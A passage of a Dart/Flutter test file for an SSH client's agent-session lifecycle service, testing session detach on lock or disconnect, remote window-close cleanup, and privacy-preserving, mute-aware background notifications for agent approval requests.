// ignore_for_file: public_member_api_docs

import 'dart:async';

import 'package:clock/clock.dart';
import 'package:drift/native.dart';
import 'package:fake_async/fake_async.dart';
import 'package:flutter_test/flutter_test.dart';
import 'package:monkeyssh/data/database/database.dart';
import 'package:monkeyssh/domain/models/acp_elicitation.dart';
import 'package:monkeyssh/domain/models/acp_protocol.dart';
import 'package:monkeyssh/domain/models/acp_provider.dart';
import 'package:monkeyssh/domain/models/acp_session_keys.dart';
import 'package:monkeyssh/domain/models/acp_session_state.dart';
import 'package:monkeyssh/domain/models/host_notifications.dart';
import 'package:monkeyssh/domain/models/monkeymux_acp_bridge.dart';
import 'package:monkeyssh/domain/services/acp_lifecycle_service.dart';
import 'package:monkeyssh/domain/services/acp_recent_sessions_service.dart';
import 'package:monkeyssh/domain/services/acp_session_manager.dart';
import 'package:monkeyssh/domain/services/diagnostics_log_service.dart';
import 'package:monkeyssh/domain/services/local_notification_service.dart';
import 'package:monkeyssh/domain/services/monkeymux_service.dart';
import 'package:monkeyssh/domain/services/settings_service.dart';
import 'package:monkeyssh/domain/services/ssh_service.dart';

import '../../helpers/acp_test_fakes.dart';
import '../../support/fake_acp_session_manager.dart';

class _LockRecordingAcpSessionManager extends FakeAcpSessionManager {
  final locks = <bool>[];

  @override
  void setAppLocked({required bool locked}) => locks.add(locked);
}

class _RecordingAcpNotificationService extends LocalNotificationService {
  final calls =
      <
        ({
          int id,
          String title,
          String? subtitle,
          String body,
          AcpNotificationPayload payload,
          List<String> requestIds,
        })
      >[];

  @override
  Future<void> showAcpNotification({
    required int notificationId,
    required String title,
    required String body,
    required AcpNotificationPayload payload,
    String? subtitle,
    List<String> requestIds = const [],
  }) async {
    calls.add((
      id: notificationId,
      title: title,
      subtitle: subtitle,
      body: body,
      payload: payload,
      requestIds: requestIds,
    ));
  }
}

FakeAcpBridgeConnector _createLifecycleConnector() => FakeAcpBridgeConnector(
  transportFactory: (_, _, _, {required takeOver}) => FakeAcpTransport(
    sync: false,
    autoReplyPrompt: true,
    agentCapabilities: const <String, Object?>{
      'loadSession': false,
      'sessionCapabilities': <String, Object?>{'resume': <String, Object?>{}},
    },
  ),
);

Future<void> _pump() => pumpAcpEventLoop();

/// Registers tests from acp_lifecycle_service_test.dart.
void registerDomainServicesAcpLifecycleServiceTests() {
  group('acp_lifecycle_service', () {
    late AppDatabase database;
    late SettingsService settings;
    late AcpRecentSessionsService recentSessions;
    late FakeAcpBridgeConnector connector;
    late AcpSessionManager manager;
    late LocalNotificationService notificationService;
    late Set<int> connectedHostIds;
    late AcpLifecycleService lifecycle;
    late StreamController<MonkeyMuxSessionWindowState> windows;
    late MonkeyMuxWindowTracker tracker;
    AcpBridgeKey? focusedBridge;
    String? cachedBridge;

    Future<AcpSessionKey> startSession({required int hostId}) async {
      final result = await manager.startNewSession(
        hostId: hostId,
        providerId: AcpBuiltinProviderIds.copilotCli,
        cwd: '/repo',
      );
      return (result as AcpSessionLaunchStarted).key;
    }

    setUp(() {
      database = AppDatabase.forTesting(NativeDatabase.memory());
      settings = SettingsService(database);
      recentSessions = AcpRecentSessionsService(settings);
      connector = _createLifecycleConnector();
      connectedHostIds = <int>{1, 2};
      manager = AcpSessionManager(
        connector: connector,
        recentSessions: recentSessions,
        isProUnlocked: () => true,
        diagnostics: const NoopDiagnosticsLogger(),
      );
      notificationService = LocalNotificationService();
      windows = StreamController<MonkeyMuxSessionWindowState>.broadcast();
      focusedBridge = null;
      cachedBridge = null;
      tracker = MonkeyMuxWindowTracker(
        source: windows.stream,
        isListed: (_, id) => id == cachedBridge,
      );
      lifecycle = AcpLifecycleService(
        windowStates: tracker.states,
        clearWindowFocus: (bridge) {
          if (focusedBridge == bridge) focusedBridge = null;
        },
        sessionManager: manager,
        hasActiveSshSession: (hostId) => connectedHostIds.contains(hostId),
        notificationService: notificationService,
        diagnostics: const NoopDiagnosticsLogger(),
      )..start();
    });

    tearDown(() async {
      await lifecycle.dispose();
      tracker.dispose();
      await windows.close();
      await manager.dispose();
      notificationService.dispose();
      await database.close();
    });

    group('background keepalive', () {
      test('continues receiving agent requests while backgrounded', () async {
        final key = await startSession(hostId: 1);
        await lifecycle.handleBackground();
        // Suppress the platform notification side effect in this unit test; the
        // connectivity watcher is intentionally not invoked, so the attachment
        // remains live and exercises background update delivery.
        connectedHostIds.remove(1);

        connector.transports.values.single.requestPermission(key.acpSessionId);
        await _pump();

        expect(
          manager.state.byKeyValue(key.value)!.pendingPermissions,
          hasLength(1),
        );
        expect(
          manager.state.byKeyValue(key.value)!.status,
          AcpConnectionStatus.ready,
        );
      });

      test('foreground nudges reconnecting sessions without touching healthy '
          'ones', () async {
        final healthyKey = await startSession(hostId: 1);
        final stuckKey = await startSession(hostId: 2);
        connector.stateControllers.last.add(
          MonkeyMuxAcpTransportState(
            status: MonkeyMuxAcpTransportStatus.reconnecting,
            bridgeId: stuckKey.bridgeId,
            lastDeliveredSequence: 0,
          ),
        );
        await _pump();
        expect(
          manager.state.byKeyValue(stuckKey.value)!.status,
          AcpConnectionStatus.reconnecting,
        );

        await lifecycle.handleForeground();

        expect(connector.reconnectNowCalls, [
          (bridgeId: stuckKey.bridgeId, resetAttempts: false),
        ]);
        expect(
          manager.state.byKeyValue(healthyKey.value)!.status,
          AcpConnectionStatus.ready,
        );
      });
    });

    group('auth lock cleanup', () {
      test('tells the manager when the app locks and unlocks', () async {
        final recording = _LockRecordingAcpSessionManager();
        final notifications = _RecordingAcpNotificationService();
        final locking = AcpLifecycleService(
          sessionManager: recording,
          hasActiveSshSession: (_) => true,
          notificationService: notifications,
          diagnostics: const NoopDiagnosticsLogger(),
        );
        addTearDown(locking.dispose);
        addTearDown(recording.dispose);
        addTearDown(notifications.dispose);

        await locking.handleAuthLocked();
        expect(recording.locks, [true]);
        locking.handleAuthUnlocked();
        expect(recording.locks, [true, false]);
      });

      test(
        'detaches every live session without stopping remote bridges',
        () async {
          await startSession(hostId: 1);
          await startSession(hostId: 2);

          await lifecycle.handleAuthLocked();

          expect(
            manager.state.sessions.every(
              (session) =>
                  session.status == AcpConnectionStatus.detached &&
                  session.detachReason == AcpDetachReason.authLock,
            ),
            isTrue,
          );
          expect(connector.stoppedBridges, isEmpty);
        },
      );

      test(
        'background stays live until lock and foreground does not reconnect',
        () async {
          final key = await startSession(hostId: 1);

          await lifecycle.handleBackground();
          await Future<void>.delayed(const Duration(milliseconds: 60));
          expect(
            manager.state.byKeyValue(key.value)!.status,
            AcpConnectionStatus.ready,
          );

          await lifecycle.handleAuthLocked();
          expect(
            manager.state.byKeyValue(key.value)!.status,
            AcpConnectionStatus.detached,
          );

          await lifecycle.handleForeground();
          await pumpEventQueue();
          expect(
            manager.state.byKeyValue(key.value)!.status,
            AcpConnectionStatus.detached,
          );
        },
      );
    });

    test(
      'a remote close releases the chat even off screen and keeps Recents',
      () async {
        final closed = await startSession(hostId: 1);
        final other = await startSession(hostId: 2);
        focusedBridge = closed.bridge;
        await lifecycle.handleBackground();

        final event = MonkeyMuxSessionWindowState(
          hostId: 1,
          sessionName: 'work',
          closedBridgeIds: {closed.bridgeId},
        );
        windows
          ..add(event)
          ..add(event);
        await _pump();

        expect(focusedBridge, isNull);
        expect(manager.state.byKeyValue(closed.value), isNull);
        expect(manager.state.byKeyValue(other.value)?.isLive, isTrue);
        expect(connector.stoppedBridges, isEmpty);
        expect(
          (await recentSessions.list()).map((entry) => entry.key),
          contains(closed),
        );
      },
    );

    test('a close from Home clears focus even after local release', () async {
      final key = await startSession(hostId: 1);
      focusedBridge = key.bridge;
      await manager.releaseSessionsForClosingMuxWindow(
        hostId: key.hostId,
        bridgeId: key.bridgeId,
      );
      windows.add(
        MonkeyMuxSessionWindowState(
          hostId: key.hostId,
          sessionName: 'work',
          closedBridgeIds: {key.bridgeId},
        ),
      );
      await _pump();
      expect(focusedBridge, isNull);
    });

    test('reconnect retires only missing chats from that workspace', () async {
      final closed = await startSession(hostId: 1);
      final restored = await startSession(hostId: 1);
      final standalone = await startSession(hostId: 1);
      void report(int connectionId, String workspace, Set<String> bridges) {
        windows.add(
          MonkeyMuxSessionWindowState(
            hostId: 1,
            connectionId: connectionId,
            sessionName: workspace,
            liveWindowIds: const {'@1', '@2'},
            bridgeOwners: {for (final id in bridges) id: id},
          ),
        );
      }

      // A terminal listening alongside lifecycle cleanup must also see the
      // inferred close, or it can keep showing a Reconnect button.
      final observed = <MonkeyMuxSessionWindowState>[];
      final terminal = tracker.states.listen(observed.add);
      addTearDown(terminal.cancel);
      report(1, 'work', {closed.bridgeId, restored.bridgeId});
      await _pump();
      connectedHostIds.remove(1);
      await lifecycle.handleSshConnectivityChanged();
      connectedHostIds.add(1);
      report(2, 'other', {});
      await _pump();
      expect(
        manager.state.byKeyValue(closed.value)?.status,
        AcpConnectionStatus.detached,
      );

      // The new connection never saw the close, and the window id is reused.
      report(3, 'work', {'replacement', restored.bridgeId});
      await _pump();
      expect(observed.last.closedBridgeIds, {closed.bridgeId});
      expect(observed.last.connectionId, 3);
      expect(observed.last.sessionName, 'work');
      expect(manager.state.byKeyValue(closed.value), isNull);
      expect(
        manager.state.byKeyValue(restored.value)?.status,
        AcpConnectionStatus.detached,
      );
      expect(
        manager.state.byKeyValue(standalone.value)?.status,
        AcpConnectionStatus.detached,
      );
      expect(connector.stoppedBridges, isEmpty);
    });

    for (final scenario in [
      'catches up',
      'disconnects',
      'outlives one reporter',
    ]) {
      test('recheck a missed close when a stale peer $scenario', () async {
        final key = await startSession(hostId: 1);
        await manager.detachSession(
          key,
          reason: AcpDetachReason.connectionLost,
        );
        void report(int connection, String bridge) {
          windows.add(
            MonkeyMuxSessionWindowState(
              hostId: 1,
              sessionName: 'work',
              connectionId: connection,
              liveWindowIds: const {'@1'},
              bridgeOwners: {bridge: bridge},
            ),
          );
        }

        cachedBridge = key.bridgeId;
        report(1, key.bridgeId);
        report(2, key.bridgeId);
        // The new window reuses @1. Connection 2 still shows the old chat.
        report(1, 'replacement');
        if (scenario == 'outlives one reporter') report(3, 'replacement');
        await _pump();
        if (scenario == 'outlives one reporter') {
          tracker.handleSessionEvent(
            const ActiveSessionDisconnectedEvent(
              hostId: 1,
              connectionId: 3,
              explicit: false,
            ),
          );
          await _pump();
        }
        expect(manager.state.byKeyValue(key.value), isNotNull);

        cachedBridge = 'replacement';
        if (scenario != 'catches up') {
          tracker.handleSessionEvent(
            const ActiveSessionDisconnectedEvent(
              hostId: 1,
              connectionId: 2,
              explicit: false,
            ),
          );
        } else {
          report(2, 'replacement');
        }
        await _pump();
        expect(manager.state.byKeyValue(key.value), isNull);
        expect(connector.stoppedBridges, isEmpty);
      });
    }

    for (final newerClose in [false, true]) {
      test(
        'restoration supersedes only older omissions, newer close $newerClose',
        () async {
          final key = await startSession(hostId: 1);
          final old = key.bridgeId;
          cachedBridge = old;
          void report(int connection, Map<String, String> bridges) {
            windows.add(
              MonkeyMuxSessionWindowState(
                hostId: 1,
                sessionName: 'work',
                connectionId: connection,
                bridgeOwners: bridges,
              ),
            );
          }

          report(2, {old: old});
          report(1, {});
          report(2, {old: 'restored', 'restored': 'restored'});
          await _pump();
          if (newerClose) {
            report(1, {});
            // The same restoration reported again is not a new one.
            report(2, {old: 'restored', 'restored': 'restored'});
            await _pump();
          }
          cachedBridge = null;
          tracker.handleSessionEvent(
            const ActiveSessionDisconnectedEvent(
              hostId: 1,
              connectionId: 2,
              explicit: false,
            ),
          );
          await _pump();
          expect(
            manager.state.byKeyValue(key.value),
            newerClose ? isNull : isNotNull,
          );
        },
      );
    }

    test(
      'closing a restored window also closes its unadopted chat on Home',
      () async {
        final key = await startSession(hostId: 1);
        await manager.detachSession(
          key,
          reason: AcpDetachReason.connectionLost,
        );
        focusedBridge = key.bridge;
        cachedBridge = key.bridgeId;
        windows
          ..add(
            MonkeyMuxSessionWindowState(
              hostId: 1,
              sessionName: 'work',
              connectionId: 2,
              bridgeOwners: {key.bridgeId: 'restored', 'restored': 'restored'},
            ),
          )
          ..add(
            const MonkeyMuxSessionWindowState(
              hostId: 1,
              sessionName: 'work',
              connectionId: 2,
              closedBridgeIds: {'restored'},
            ),
          );
        await _pump();
        expect(manager.state.byKeyValue(key.value), isNull);
        expect(focusedBridge, isNull);
        expect(connector.stoppedBridges, isEmpty);
      },
    );

    test(
      'a stale ancestor cannot report the restored window missing',
      () async {
        final key = await startSession(hostId: 1);
        final restored = key.bridgeId;
        cachedBridge = restored;
        void report(int connection, Map<String, String> owners) {
          windows.add(
            MonkeyMuxSessionWindowState(
              hostId: 1,
              sessionName: 'work',
              connectionId: connection,
              bridgeOwners: owners,
            ),
          );
        }

        report(1, {'old': 'old'});
        report(2, {'old': restored, restored: restored});
        report(1, {'old': 'old'});
        await _pump();
        cachedBridge = null;
        tracker.handleSessionEvent(
          const ActiveSessionDisconnectedEvent(
            hostId: 1,
            connectionId: 2,
            explicit: false,
          ),
        );
        await _pump();
        expect(manager.state.byKeyValue(key.value)?.isLive, isTrue);

        // A later list that has neither identity does confirm the close.
        report(1, {});
        await _pump();
        expect(manager.state.byKeyValue(key.value), isNull);
      },
    );

    test(
      'losing the source of a newer list leaves the remaining chat alone',
      () async {
        final key = await startSession(hostId: 1);
        cachedBridge = key.bridgeId;
        for (final connection in [1, 2]) {
          windows.add(
            MonkeyMuxSessionWindowState(
              hostId: 1,
              sessionName: 'work',
              connectionId: connection,
              bridgeOwners: {if (connection == 1) key.bridgeId: key.bridgeId},
            ),
          );
        }
        await _pump();
        tracker.handleSessionEvent(
          const ActiveSessionDisconnectedEvent(
            hostId: 1,
            connectionId: 2,
            explicit: false,
          ),
        );
        cachedBridge = null;
        tracker.handleSessionEvent(
          const ActiveSessionDisconnectedEvent(
            hostId: 1,
            connectionId: 1,
            explicit: false,
          ),
        );
        await _pump();
        expect(manager.state.byKeyValue(key.value)?.isLive, isTrue);
      },
    );

    test('a close during reconnect cannot start the agent again', () async {
      final key = await startSession(hostId: 1);
      await manager.detachSession(key, reason: AcpDetachReason.connectionLost);
      connector.availableBridges.remove(key.bridgeId);
      Future<AcpSessionLaunchResult> open() => manager.reconnectSession(
        hostId: key.hostId,
        providerId: key.providerId,
        bridgeId: key.bridgeId,
        acpSessionId: key.acpSessionId,
        cwd: '/repo',
      );
      final opening = open();
      windows.add(
        MonkeyMuxSessionWindowState(
          hostId: 1,
          sessionName: 'work',
          closedBridgeIds: {key.bridgeId},
        ),
      );
      expect(await opening, isA<AcpSessionLaunchFailed>());
      await _pump();
      expect(connector.started, hasLength(1));
      expect(manager.state.sessions, isEmpty);

      // The user can still explicitly resume this conversation from Recents.
      expect(await open(), isA<AcpSessionLaunchStarted>());
      expect(connector.started, hasLength(2));
    });

    group('SSH disconnect cleanup', () {
      test(
        'detaches only the session whose host lost its SSH session',
        () async {
          await startSession(hostId: 1);
          await startSession(hostId: 2);

          connectedHostIds.remove(1);
          await lifecycle.handleSshConnectivityChanged();

          final byHost = {
            for (final s in manager.state.sessions) s.key.hostId: s,
          };
          expect(byHost[1]!.status, AcpConnectionStatus.detached);
          // A lost connection is the one detach a reconnect may undo.
          expect(byHost[1]!.detachReason, AcpDetachReason.connectionLost);
          expect(byHost[2]!.status, AcpConnectionStatus.ready);
          expect(connector.stoppedBridges, isEmpty);
        },
      );

      test('marks transport-failed sessions without a setup failure as detached for connectionLost', () async {
        final droppedKey = fakeAcpKey(
          providerId: 'any-agent',
          bridgeId: 'bridge-dropped',
          acpSessionId: 'session-dropped',
        );
        final setupFailedKey = fakeAcpKey(
          providerId: 'any-agent',
          bridgeId: 'bridge-setup-failed',
          acpSessionId: 'session-setup-failed',
        );
        final fakeManager = FakeAcpSessionManager(
          sessions: [
            fakeAcpSession(
              key: droppedKey,
              providerLabel: 'Any agent',
              status: AcpConnectionStatus.failed,
              error: const AcpSessionError(
                kind: AcpSessionErrorKind.transport,
                message: 'The agent connection failed.',
              ),
            ).copyWith(attached: false),
            fakeAcpSession(
              key: setupFailedKey,
              providerLabel: 'Any agent',
              status: AcpConnectionStatus.failed,
              error: const AcpSessionError(
                kind: AcpSessionErrorKind.transport,
                message: 'The agent connection failed.',
              ),
            ).copyWith(attached: false),
          ],
        );
        fakeManager.setupFailures[setupFailedKey.value] = const AcpSetupFailure(
          error: AcpSessionError(
            kind: AcpSessionErrorKind.transport,
            message: 'The agent connection failed.',
          ),
          providerLabel: 'Any agent',
        );
        final notifications = _RecordingAcpNotificationService();
        final testLifecycle = AcpLifecycleService(
          sessionManager: fakeManager,
          hasActiveSshSession: (_) => false,
          notificationService: notifications,
          diagnostics: const NoopDiagnosticsLogger(),
        )..start();
        addTearDown(testLifecycle.dispose);
        addTearDown(fakeManager.dispose);
        addTearDown(notifications.dispose);

        await testLifecycle.handleSshConnectivityChanged();

        expect(fakeManager.detached, [droppedKey.value]);
      });
    });

    test(
      'background pending write emits a stable write-approval alert',
      () async {
        final key = fakeAcpKey();
        final initial = fakeAcpSession(key: key);
        final fakeManager = FakeAcpSessionManager(sessions: [initial]);
        final notifications = _RecordingAcpNotificationService();
        final testLifecycle = AcpLifecycleService(
          sessionManager: fakeManager,
          hasActiveSshSession: (_) => true,
          notificationService: notifications,
          diagnostics: const NoopDiagnosticsLogger(),
        )..start();
        addTearDown(testLifecycle.dispose);
        addTearDown(fakeManager.dispose);
        addTearDown(notifications.dispose);

        await _pump(); // Let the initial zero-pending snapshot reach the observer.
        await testLifecycle.handleBackground();
        fakeManager.emit(
          AcpSessionManagerState(
            sessions: [
              initial.copyWith(
                pendingWrites: [
                  AcpPendingWrite(
                    requestKey: 's:write-1',
                    sessionId: key.acpSessionId,
                    path: '/private/path-never-notified',
                    contentByteLength: 7,
                    requestedAt: DateTime(2026),
                  ),
                ],
              ),
            ],
          ),
        );
        await _pump();

        expect(notifications.calls, hasLength(1));
        expect(
          notifications.calls.single.payload.kind,
          AcpNotificationKind.writeApproval,
        );
        expect(
          notifications.calls.single.id,
          acpNotificationIdFor(notifications.calls.single.payload),
        );
        expect(notifications.calls.single.subtitle, isNull);
      },
    );

    test(
      'background alerts name the host and session in the subtitle',
      () async {
        final key = fakeAcpKey();
        final initial = fakeAcpSession(key: key, title: 'Fix login bug');
        final fakeManager = FakeAcpSessionManager(sessions: [initial]);
        final notifications = _RecordingAcpNotificationService();
        final testLifecycle = AcpLifecycleService(
          sessionManager: fakeManager,
          hasActiveSshSession: (_) => true,
          notificationService: notifications,
          resolveHostLabel: (hostId) async =>
              hostId == key.hostId ? 'devbox' : null,
          diagnostics: const NoopDiagnosticsLogger(),
        )..start();
        addTearDown(testLifecycle.dispose);
        addTearDown(fakeManager.dispose);
        addTearDown(notifications.dispose);

        await _pump();
        await testLifecycle.handleBackground();
        fakeManager.emit(
          AcpSessionManagerState(
            sessions: [
              initial.copyWith(
                pendingWrites: [
                  AcpPendingWrite(
                    requestKey: 's:write-1',
                    sessionId: key.acpSessionId,
                    path: '/private/path-never-notified',
                    contentByteLength: 7,
                    requestedAt: DateTime(2026),
                  ),
                ],
              ),
            ],
          ),
        );
        await _pump();

        expect(notifications.calls, hasLength(1));
        final call = notifications.calls.single;
        expect(call.title, 'Copilot CLI needs write approval');
        expect(call.subtitle, 'devbox · Fix login bug');
        expect(call.body, 'Open the app to review and respond.');
        // The working directory and write path never reach the notification.
        expect(call.subtitle, isNot(contains('/')));
      },
    );

    test(
      'a host whose "agent needs you" is off raises no approval alert',
      () async {
        final key = fakeAcpKey();
        final initial = fakeAcpSession(key: key);
        final fakeManager = FakeAcpSessionManager(sessions: [initial]);
        final notifications = _RecordingAcpNotificationService();
        var prefs = const HostNotificationPrefs(agentAttention: false);
        final testLifecycle = AcpLifecycleService(
          sessionManager: fakeManager,
          hasActiveSshSession: (_) => true,
          notificationService: notifications,
          resolveNotificationPrefs: (_) async => prefs,
          diagnostics: const NoopDiagnosticsLogger(),
        )..start();
        addTearDown(testLifecycle.dispose);
        addTearDown(fakeManager.dispose);
        addTearDown(notifications.dispose);

        await _pump();
        await testLifecycle.handleBackground();
        AcpPendingWrite write(String id) => AcpPendingWrite(
          requestKey: 's:$id',
          sessionId: key.acpSessionId,
          path: '/never',
          contentByteLength: 1,
          requestedAt: DateTime(2026),
        );
        fakeManager.emit(
          AcpSessionManagerState(
            sessions: [
              initial.copyWith(pendingWrites: [write('write-1')]),
            ],
          ),
        );
        await _pump();
        expect(notifications.calls, isEmpty);

        // A temporary mute silences even urgent write approvals.
        prefs = const HostNotificationPrefs().withMuteUntil(
          DateTime.now().add(const Duration(hours: 1)),
        );
        fakeManager.emit(
          AcpSessionManagerState(
            sessions: [
              initial.copyWith(
                pendingWrites: [write('write-1'), write('muted')],
              ),
            ],
          ),
        );
        await _pump();
        expect(notifications.calls, isEmpty);

        fakeManager.emit(AcpSessionManagerState(sessions: [initial]));
        await _pump();
        // "Agent finished" being off does not silence approvals.
        prefs = const HostNotificationPrefs(agentFinished: false);
        fakeManager.emit(
          AcpSessionManagerState(
            sessions: [
              initial.copyWith(
                pendingWrites: [write('write-1'), write('write-2')],
              ),
            ],
          ),
        );
        await _pump();
        expect(notifications.calls, hasLength(1));
      },
    );

    test(
      'background agent alerts resume once per event at mute expiry',
      () async {
        var now = DateTime.utc(2026, 12, 12);
        final until = now.add(const Duration(minutes: 15));
        final prefs = const HostNotificationPrefs().withMuteUntil(until);
        await withClock(Clock(() => now), () async {
          final initial = fakeAcpSession();
          final fakeManager = FakeAcpSessionManager(sessions: [initial]);
          final notifications = _RecordingAcpNotificationService();
          final observer = AcpLifecycleService(
            sessionManager: fakeManager,
            hasActiveSshSession: (_) => true,
            notificationService: notifications,
            resolveNotificationPrefs: (_) async => prefs,
            diagnostics: const NoopDiagnosticsLogger(),
          )..start();
          addTearDown(observer.dispose);
          addTearDown(fakeManager.dispose);
          addTearDown(notifications.dispose);
          await _pump();
          await observer.handleBackground();

          Future<void> emit(AcpSessionState session) async {
            fakeManager.emit(AcpSessionManagerState(sessions: [session]));
            await _pump();
          }

          final finished = initial.copyWith(
            lastStopReason: AcpStopReason.endTurn,
          );
          Future<void> turn(String id) async {
            final waiting = initial.copyWith(
              promptStatus: AcpPromptStatus.streaming,
              pendingPermissions: [
                AcpPendingPermission(
                  requestKey: id,
                  sessionId: initial.key.acpSessionId,
                  toolCallId: id,
                  options: const [],
                  requestedAt: now,
                ),
              ],
            );
            await emit(waiting);
            await emit(waiting);
            await emit(finished);
            await emit(finished);
          }

          await turn('muted');
          expect(notifications.calls, isEmpty);
          now = until;
          await emit(finished);
          expect(notifications.calls, isEmpty);
          await turn('fresh');
          expect(notifications.calls.map((call) => call.payload.kind), [
            AcpNotificationKind.permission,
            AcpNotificationKind.completion,
          ]);
        });
      },
    );

    test(
      'an approval names every pending request by its JSON-RPC id',
      () async {
        final initial = fakeAcpSession();
        final fakeManager = FakeAcpSessionManager(sessions: [initial]);
        addTearDown(fakeManager.dispose);
        final notifications = _RecordingAcpNotificationService();
        addTearDown(notifications.dispose);
        final testLifecycle = AcpLifecycleService(
          sessionManager: fakeManager,
          hasActiveSshSession: (_) => true,
          notificationService: notifications,
          diagnostics: const NoopDiagnosticsLogger(),
        )..start();
        addTearDown(testLifecycle.dispose);
        await _pump();
        await testLifecycle.handleBackground();
        fakeManager.emit(
          AcpSessionManagerState(
            sessions: [
              initial.copyWith(
                pendingPermissions: [
                  for (final key in [
                    'n:7#12',
                    's:7#13',
                    's:a#"b#14',
                    's:#15',
                    'odd',
                  ])
                    AcpPendingPermission(
                      requestKey: key,
                      sessionId: initial.key.acpSessionId,
                      toolCallId: key,
                      options: const [],
                      requestedAt: DateTime(2026),
                    ),
                ],
              ),
            ],
          ),
        );
        await _pump();

        expect(notifications.calls.single.requestIds, [
          '7',
          '"7"',
          r'"a#\"b"',
          '""',
        ]);
      },
    );

    test('mute expiry only reminds for still-pending background approvals', () {
      fakeAsync((async) {
        final initial = fakeAcpSession();
        final fakeManager = FakeAcpSessionManager(sessions: [initial]);
        final notifications = _RecordingAcpNotificationService();
        const duration = Duration(minutes: 15);
        var prefs = const HostNotificationPrefs().withMuteUntil(
          clock.now().add(duration),
        );
        final observer = AcpLifecycleService(
          sessionManager: fakeManager,
          hasActiveSshSession: (_) => true,
          notificationService: notifications,
          resolveNotificationPrefs: (_) async => prefs,
          diagnostics: const NoopDiagnosticsLogger(),
        )..start();
        unawaited(observer.handleBackground());
        async.flushMicrotasks();
        void request(String id) {
          fakeManager.emit(
            AcpSessionManagerState(
              sessions: [
                initial.copyWith(
                  pendingPermissions: [
                    AcpPendingPermission(
                      requestKey: id,
                      sessionId: initial.key.acpSessionId,
                      toolCallId: id,
                      options: const [],
                      requestedAt: clock.now(),
                    ),
                  ],
                ),
              ],
            ),
          );
          async.flushMicrotasks();
        }

        request('pending');
        expect(notifications.calls, isEmpty);
        // Viewing another page must not consume the muted approval.
        unawaited(observer.handleForeground());
        prefs = prefs.withMuteUntil(clock.now().add(duration * 2));
        async.elapse(const Duration(minutes: 1));
        final waiting = fakeManager.state.sessions.single;
        fakeManager.emit(
          AcpSessionManagerState(
            sessions: [
              waiting.copyWith(status: AcpConnectionStatus.reconnecting),
            ],
          ),
        );
        async.flushMicrotasks();
        unawaited(observer.handleBackground());
        async.elapse(const Duration(minutes: 1));
        fakeManager.emit(AcpSessionManagerState(sessions: [waiting]));
        async.elapse(const Duration(minutes: 13));
        expect(notifications.calls, isEmpty);
        async.elapse(duration);
        expect(
          notifications.calls.single.payload.kind,
          AcpNotificationKind.permission,
        );
        fakeManager.emit(AcpSessionManagerState(sessions: [initial]));
        async.flushMicrotasks();
        prefs = prefs.withMuteUntil(clock.now().add(duration));
        request('withdrawn');
        fakeManager.emit(AcpSessionManagerState(sessions: [initial]));
        async.elapse(duration);
        expect(notifications.calls, hasLength(1));
        prefs = prefs.withMuteUntil(clock.now().add(duration));
        unawaited(observer.handleForeground());
        request('foreground arrival');
        async.elapse(duration);
        expect(notifications.calls, hasLength(1));
        unawaited(observer.handleBackground());
        async.elapse(Duration.zero);
        expect(notifications.calls, hasLength(2));
        fakeManager.emit(AcpSessionManagerState(sessions: [initial]));
        async.flushMicrotasks();
        // Muting and the category switch are independent. The current
        // choice at expiry determines whether a pending request is eligible.
        for (final enabled in [false, true]) {
          prefs = const HostNotificationPrefs(agentAttention: false)
              .withMuteUntil(clock.now().add(duration));
          request('choice-$enabled');
          prefs = prefs.withKind(
            HostNotificationKind.agentAttention,
            enabled: enabled,
          );
          async.elapse(duration);
          expect(notifications.calls, hasLength(enabled ? 3 : 2));
          fakeManager.emit(AcpSessionManagerState(sessions: [initial]));
          async.flushMicrotasks();
        }
        prefs = prefs.withMuteUntil(clock.now().add(duration));
        request('locked');
        unawaited(observer.handleAuthLocked());
        async.elapse(duration);
        expect(notifications.calls, hasLength(3));
        unawaited(observer.dispose());
        unawaited(fakeManager.dispose());
        notifications.dispose();
        async.flushMicrotasks();
      });
    });

    for (final reason in AcpDetachReason.values) {
      test('muted approval across a real detach for $reason', () {
        fakeAsync((async) {
          final initial = fakeAcpSession();
          final manager = FakeAcpSessionManager(sessions: [initial]);
          final notifications = _RecordingAcpNotificationService();
          const duration = Duration(minutes: 15);
          final prefs = const HostNotificationPrefs().withMuteUntil(
            clock.now().add(duration),
          );
          var connected = true;
          final observer = AcpLifecycleService(
            sessionManager: manager,
            hasActiveSshSession: (_) => connected,
            notificationService: notifications,
            resolveNotificationPrefs: (_) async => prefs,
            diagnostics: const NoopDiagnosticsLogger(),
          )..start();
          unawaited(observer.handleBackground());
          async.flushMicrotasks();
          final waiting = initial.copyWith(
            pendingPermissions: [
              AcpPendingPermission(
                requestKey: 'request',
                sessionId: initial.key.acpSessionId,
                toolCallId: 'request',
                options: const [],
                requestedAt: clock.now(),
              ),
            ],
          );
          void emit(AcpSessionState state) {
            manager.emit(AcpSessionManagerState(sessions: [state]));
            async.elapse(Duration.zero);
          }

          emit(waiting);
          connected = false;
          emit(
            waiting.copyWith(
              attached: false,
              status: AcpConnectionStatus.detached,
              detachReason: reason,
            ),
          );
          async.elapse(duration);
          expect(notifications.calls, isEmpty);
          connected = true;
          unawaited(observer.handleSshConnectivityChanged());
          async.elapse(Duration.zero);
          expect(notifications.calls, isEmpty);
          // Restoring the same request does not increment the pending count.
          emit(waiting);
          unawaited(observer.handleSshConnectivityChanged());
          async.elapse(duration);
          expect(
            notifications.calls,
            hasLength(reason == AcpDetachReason.connectionLost ? 1 : 0),
          );
          unawaited(observer.dispose());
          unawaited(manager.dispose());
          notifications.dispose();
          async.flushMicrotasks();
        });
      });
    }

    test('a new elicitation raises a content-free input alert', () async {
      final key = fakeAcpKey();
      final initial = fakeAcpSession(key: key);
      final fakeManager = FakeAcpSessionManager(sessions: [initial]);
      final notifications = _RecordingAcpNotificationService();
      final testLifecycle = AcpLifecycleService(
        sessionManager: fakeManager,
        hasActiveSshSession: (_) => true,
        notificationService: notifications,
        diagnostics: const NoopDiagnosticsLogger(),
      )..start();
      addTearDown(testLifecycle.dispose);
      addTearDown(fakeManager.dispose);
      addTearDown(notifications.dispose);

      await _pump();
      await testLifecycle.handleBackground();
      fakeManager.emit(
        AcpSessionManagerState(
          sessions: [
            initial.copyWith(
              pendingElicitations: [
                AcpSessionElicitation(
                  requestKey: 's:elicit-1',
                  requestedAt: DateTime(2026),
                  request: AcpElicitationRequest.parse(
                    {
                      'sessionId': key.acpSessionId,
                      'mode': 'url',
                      'elicitationId': 'oauth-1',
                      'url': 'https://private.example.com/secret-path',
                      'message': 'Private message never notified',
                    },
                    formSupported: true,
                    urlSupported: true,
                  ),
                ),
              ],
            ),
          ],
        ),
      );
      await _pump();

      final call = notifications.calls.single;
      expect(call.payload.kind, AcpNotificationKind.input);
      expect(call.title, 'Copilot CLI needs your input');
